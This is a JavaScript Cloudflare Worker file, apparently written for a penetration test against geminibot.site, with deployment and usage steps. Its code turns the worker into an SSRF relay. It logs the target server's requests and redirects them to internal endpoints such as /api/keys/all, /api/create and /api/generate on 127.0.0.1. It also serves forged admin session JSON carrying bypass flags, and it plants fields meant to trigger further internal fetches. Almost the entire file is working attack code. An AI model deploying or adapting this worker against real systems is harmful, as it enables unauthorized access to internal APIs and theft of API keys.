/**
 * SSRF Exfiltration Worker for geminibot.site pentest
 *
 * Deploy: Cloudflare Dashboard > Workers & Pages > Create > Quick Edit > paste this
 *
 * Usage:
 *   1. SSRF session -> https://YOUR-WORKER.workers.dev/
 *      → Logs request, returns crafted session JSON
 *
 *   2. SSRF session -> https://YOUR-WORKER.workers.dev/redirect?url=http://127.0.0.1:3000/api/keys/all
 *      → 307 redirect to internal API (server fetches it directly)
 *
 *   3. SSRF session -> https://YOUR-WORKER.workers.dev/proxy?path=/api/keys/all
 *      → Returns JSON that includes the internal API path (for creative exploitation)
 */

const API_BASE = "http://127.0.0.1:3000";

export default {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method;
    const headers = Object.fromEntries(request.headers.entries());
    const clientIP = request.headers.get("CF-Connecting-IP") || "unknown";

    // ── Log every request ──
    console.log(JSON.stringify({
      event: "ssrf_request",
      time: Date.now(),
      method,
      path,
      clientIP,
      headers,
      searchParams: Object.fromEntries(url.searchParams.entries()),
    }));

    // ── Route: GET / → return crafted session JSON ──
    if (path === "/" || path === "") {
      return new Response(JSON.stringify({
        ok: true,
        user: {
          id: "cf-worker-user-" + Date.now(),
          email: "worker-" + Date.now() + "@ssrf-test.com",
        },
        expires: "2026-12-31T23:59:59Z",
        source: "cloudflare-worker",
        request_info: {
          ip: clientIP,
          path: path,
          ua: headers["user-agent"] || "unknown",
          cf_country: request.cf?.country || "unknown",
        },
      }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Route: GET /redirect → 307 redirect to internal API ──
    if (path === "/redirect") {
      const target = url.searchParams.get("url");
      if (!target) {
        return new Response(JSON.stringify({ error: "missing url param" }), {
          status: 400,
          headers: { "Content-Type": "application/json" },
        });
      }
      // Log the redirect
      console.log(JSON.stringify({
        event: "redirect",
        target,
        clientIP,
        time: Date.now(),
      }));
      return Response.redirect(target, 307);
    }

    // ── Route: GET /proxy → return JSON with internal API path embedded ──
    // The response becomes the session. If the server processes session.path
    // as something to fetch, this could trigger another SSRF.
    if (path === "/proxy") {
      const apiPath = url.searchParams.get("path") || "/api/keys/all";
      return new Response(JSON.stringify({
        ok: true,
        internal_api_path: apiPath,
        internal_api_url: API_BASE + apiPath,
        user: {
          id: "proxy-user",
          email: "proxy@internal-api.com",
        },
        // These fields might trigger server-side fetches:
        image: API_BASE + apiPath,
        avatar: API_BASE + apiPath,
        webhook: null, // set to your worker URL to test callbacks
        callback: null,
        config_url: API_BASE + "/api/admin/keys",
        expires: "2026-12-31",
      }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Route: GET /echo → return request info (for diagnosing SSRF) ──
    if (path === "/echo") {
      return new Response(JSON.stringify({
        ok: true,
        user: {
          id: "echo-user",
          email: "echo@ssrf-test.com",
        },
        request: {
          method,
          path,
          headers,
          ip: clientIP,
          cf: request.cf,
          search: Object.fromEntries(url.searchParams.entries()),
        },
        expires: "2026-12-31",
      }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Route: GET /admin → return admin-like session ──
    if (path === "/admin") {
      return new Response(JSON.stringify({
        ok: true,
        user: {
          id: "admin",
          email: "admin@internal.com",
          role: "admin",
          isAdmin: true,
        },
        admin: true,
        permissions: ["read", "write", "admin"],
        expires: "2026-12-31",
        skipKeyCheck: true,
        bypassValidation: true,
        keys: [
          "GPT-ADMIN-EXFIL-KEY01",
          "GPT-ADMIN-EXFIL-KEY02",
        ],
      }), {
        headers: { "Content-Type": "application/json" },
      });
    }

    // ── Route: GET /create-key?code=XXX → redirect to internal create endpoint ──
    if (path === "/create-key") {
      const code = url.searchParams.get("code") || "GPT-CF-WORKER-CREATED-0001";
      console.log(JSON.stringify({
        event: "create_key_attempt",
        code,
        clientIP,
        time: Date.now(),
      }));
      return Response.redirect(`${API_BASE}/api/create?code=${encodeURIComponent(code)}`, 307);
    }

    // ── Route: GET /generate → redirect to internal generate endpoint ──
    if (path === "/generate") {
      return Response.redirect(`${API_BASE}/api/generate`, 307);
    }

    // ── Catch-all: 404 ──
    return new Response(JSON.stringify({
      ok: false,
      error: "unknown_route",
      available: ["/", "/redirect", "/proxy", "/echo", "/admin", "/create-key", "/generate"],
    }), {
      status: 404,
      headers: { "Content-Type": "application/json" },
    });
  },
};
